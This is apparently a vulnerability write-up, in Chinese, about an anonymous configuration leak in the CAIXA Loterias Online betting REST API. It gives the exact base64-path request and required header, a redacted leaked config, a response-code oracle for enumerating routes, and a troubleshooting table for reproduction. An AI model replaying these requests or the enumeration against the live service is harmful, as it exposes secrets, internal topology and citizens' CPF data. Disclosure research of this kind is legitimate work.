# CAIXA SILCE 投注 REST：base64 路径 + Subcanal 头下的匿名配置泄露

## 调用契约（从前端 bundle 还原）
- `AppValue{baseUrlRest:"/silce-servico-rest/rest/v1/"}`
- 拦截器：`a.url = baseUrlRest + btoa(path) + "/"`
- 固定渠道头：`Subcanal: 1`

## 核心请求（零凭据）
```
GET /silce-servico-rest/rest/v1/cGFyYW1ldHJvcy9jb25maWd1cmF2ZWlzLXdlYg==/ HTTP/2
Host: www.loteriasonline.caixa.gov.br
Subcanal: 1
Accept: application/json, text/plain, */*
（无 Cookie / 无 Authorization）

HTTP/2 200, content-length 2445
{"versao":"2.99.10.37","dataHoraServidor":"...",
 "payload":{"mapa":{
   "nuvemApikey":"<REDACTED>",
   "hostMicroServicoApostadorHabilitado":"100;<CPF1>;<CPF2>;<CPF3>;<CPF4>;<CPF5>;<CPF6>",
   "hostMicroServicoBff":"https://<internal-host>/loterias-web/bff/v1",
   "hostMicroServicoApostadorProducao":"https://<internal-host>/loterias-web/apostador/v1/",
   "hostMicroServicoConferenciaAposta":"https://<internal-host>/silce-servico-rest/rest/v2"
 }}}
```
6 个 CPF 经 mod-11 校验全部有效（此处已脱敏）。

## 三态判据（用于路由枚举）
| 请求 | 回显 | 含义 |
|---|---|---|
| 受保护业务路由（apostas / carrinhos/ / compras/ / historico-apostas 的 b64） | `401` 67B `{"codigo":"252AF53-104AF53-NAE","mensagem":"Unauthorized","tipo":2}` | 路由存在、需鉴权 |
| 随机不存在的 b64 路径 | `404` 55B `{"codigo":"30LI67-NFE","mensagem":"Not Found","tipo":2}` | 不存在 |
| 配置/公共数据端点 | `200` + JSON | 匿名可读 |
| 缺 `Subcanal: 1` | `403` 114B `Requisição inválida` | 网关渠道校验，非鉴权 |

## 其它泄露面
- 每个响应都带 `versao` 与 `dataHoraServidor`（生产 2.99.10.37 / pilot 2.99.10.41）；
- 200 响应头 `content-security-policy` 的 connect-src 列出内部 APIM 主机
  （如 incluir-apim-silce-consulta-aposta、sispl-api-apostas-des-esteiras.<internal>）与未公开子域；
- pilot 环境同构：换 --resolve 到 pilot 主机仍 200。

## 边界
- 客户投注/购物/历史端点统一 401 Bearer；
- 按 CPF 查询投注人档案的差分为阴：白名单 CPF、自建有效 CPF、无效 CPF 均回同一 404；
- 5.88MB 球队名册中 CPF 命中 0。
→ 影响为配置/密钥/CPF 白名单/内部拓扑泄露，未取得客户交易数据。

## 失败排查
| 现象 | 原因 |
|---|---|
| 403 114B | 缺 `Subcanal: 1` |
| 404 55B | 路径段不是 base64 或缺尾部 `/` |
| 200 但 HTML | 命中 SPA fallback，路径被 rewrite |
| 代理页 | 缺 `--noproxy '*'` |